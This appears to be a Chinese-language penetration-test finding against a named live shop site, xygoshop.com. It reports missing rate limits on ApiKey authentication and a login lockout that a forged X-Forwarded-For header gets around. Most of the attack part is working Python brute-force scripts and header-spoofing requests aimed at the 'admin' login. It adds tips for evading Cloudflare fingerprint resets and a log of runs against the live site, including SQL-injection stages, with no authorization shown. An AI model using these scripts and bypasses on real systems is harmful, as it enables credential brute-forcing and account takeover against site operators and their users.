# xygoshop /api/v1/ext ApiKey 无失败限速 + /api/v1/auth/login IP 锁定键取 XFF 可绕过

## 漏洞定性（两条独立但叠加，同一自研 FastAPI 后端）
1. **对外扩展 API 的 ApiKey 认证无应用层失败限速/无锁定**
   `GET /api/v1/ext/*` 需要 `Authorization: ApiKey <key_id>.<secret>`。失败分支固定 401 且从不节流：
   同一 Session keep-alive 连发 380 次不同 key_id 的无效 key（两轮爆破 120+200 次 + 语义分层单发数发），
   全部稳定 401，无 429/403/Retry-After、无 IP/账号锁定，可长时间在线爆破不受节流约束。
2. **/api/v1/auth/login 的 IP 级失败锁定以客户端可控的 X-Forwarded-For 首值为计数键**
   同一出口 IP 已被锁成 429 时，每次带一个随机 X-Forwarded-For 即立刻恢复 401 正常校验流程；
   X-Real-IP / True-Client-IP / Forwarded 均不被采信（仍 429），证明键取自 XFF。
   锁定状态下连续 50+ 次登录尝试无一次因 IP 维度被拦。
   真正剩余限制是**用户名级锁**：同一 username 失败 4 次/15 分钟，
   回显 `{"detail":"该用户名登录失败次数过多，请 15 分钟后再试"}`（len=36）。

## 错误语义分层（可先裁剪出格式合规的 key 再爆破）
| Authorization 值 | 响应 |
|---|---|
| (无头) | 401 34B `{"detail":"Missing Authorization"}` |
| `Token x.y`（错误 scheme） | 401 41B `{"detail":"Invalid Authorization scheme"}` |
| ApiKey 段数不对 | 401 35B（Invalid Authorization 语义） |
| ApiKey 缺 secret 等格式问题 | 401 `{"detail":"Invalid API key format"}` |
| `ApiKey <id>.<格式合规但错>` | 401 28B `{"detail":"Invalid API key"}` |

五级区分让攻击者可逐级裁剪：先用语义筛出「格式合规」形态，再对 28B 分支持续爆破 secret。
timing 实测失败响应 min 96–98ms，说明每次失败都真实走校验路径（无假分支、无缓存捷径）。

## 复现（前置条件 + 请求 + 判据）
前置：
- 无需任何凭据。
- 必须用 python requests + 会话复用（curl 在该域被 Cloudflare 按 TLS 指纹间歇重置）。
- 控制速率 3-5 req/s；出口 IP 任意（无 IP 白名单）。

① 基线与语义分层：
```python
import requests
s = requests.Session()
UA = {"User-Agent": "Mozilla/5.0 ... Chrome/126.0"}
U = "https://xygoshop.com/api/v1/ext/channels"
r = s.get(U, headers=UA)                                            # 401 len=34 Missing Authorization
r = s.get(U, headers={**UA, "Authorization": "ApiKey bfs2.SECRET_FILLER_0123456789abcdef012345"})  # 401 len=28 Invalid API key
r = s.get(U, headers={**UA, "Authorization": "Token x.y"})          # 401 len=41 Invalid Authorization scheme
```

② ApiKey 爆破无节流验证：
```python
import requests, collections
s = requests.Session(); dist = collections.Counter()
UA = {"User-Agent": "Mozilla/5.0 ... Chrome/126.0"}
for i in range(120):
    r = s.get("https://xygoshop.com/api/v1/ext/channels",
              headers={**UA, "Authorization": f"ApiKey bfs{i}.SECRET_FILLER_0123456789abcdef012345"})
    dist[r.status_code] += 1
# 紧接追加 200 次，key_id 换 bfz{i}
print(dist)   # 实测 {401:120} 约 71s，再 {401:200}，两轮全程无 429/403
```
判据：所有请求 401 且无 429/Retry-After/封禁提示 → 应用层无失败限速成立。

③ IP 锁定绕过对照（先把自己打锁，再逐头对照，同一出口 IP 同一时刻）：
```
POST /api/v1/auth/login  {"username":"admin","password":"<错口令>"}
  不带伪造头    → 429 {"detail":"该IP登录失败次数过多，请 9 分钟后再试"}      ← 基线已锁
  + X-Forwarded-For: <随机公网IP>          → 401 {"detail":"用户名或密码错误"}  ← 键=XFF
  + X-Forwarded-For: <IP1>, <IP2> (链式)   → 401 同上                          ← 取首值
  + X-Real-IP: <随机IP>                    → 仍 429                            ← 不采信
  + True-Client-IP: <随机IP>               → 仍 429                            ← 不采信
  + Forwarded: for=<随机IP>                → 仍 429                            ← 不采信
```
判据：仅 XFF 系恢复 401、其余头仍 429 → 计数键确认为 XFF 首值。
绕过后锁定态下连发 50+ 登录尝试（每次随机 XFF），无一次 IP 429。

## 失败时常见原因
- curl 直接打被 Cloudflare TLS 指纹重置 → 换 python requests 会话（OpenSSL 3.x 指纹可过）。
- 收到 `{"detail":"该用户名登录失败次数过多..."}` → 撞到**用户名级锁**（4 次/15 分钟），
  这不是 IP 锁，换 XFF 无效；只能换用户名或等窗口过。
- 加了 XFF 仍 429 → 确认带的是 XFF（本目标只认它）；中间 CDN 若清洗 XFF 则失效（本目标 CF 不清洗）。

## 验证记录
2026-11-03 本机 macOS（python3.13 / requests 2.33.1 / OpenSSL 3.5.9）对 https://xygoshop.com：
- probe5.py：announcements 200 基线 → 120 次 ApiKey bfs{i} 全 401 → 追加 200 次 bfz{i} 全 401，两轮均无 429/403。
- probe1.py：A01/A08/A09/A10/A11/B03 分别确认五种错误语义长度 34/35/41/28B。
- probe3_timing2.py：失败响应 min 96–98ms，证明每次走真实校验路径。
- XFF 对照：同出口 429 状态下 XFF→401、X-Real-IP/True-Client-IP/Forwarded→仍 429。
- stage2_sqli / deep / deep2 全程每请求随机 XFF，50+ 次登录尝试无一次 IP 429；仅 admin 遇用户名级锁。
- 脚本落盘：data/tasks/7/i624（probe1/probe5/probe3_timing2）、data/tasks/7/i987（xff.json/xff.log/stage2_sqli.log/deep.log）。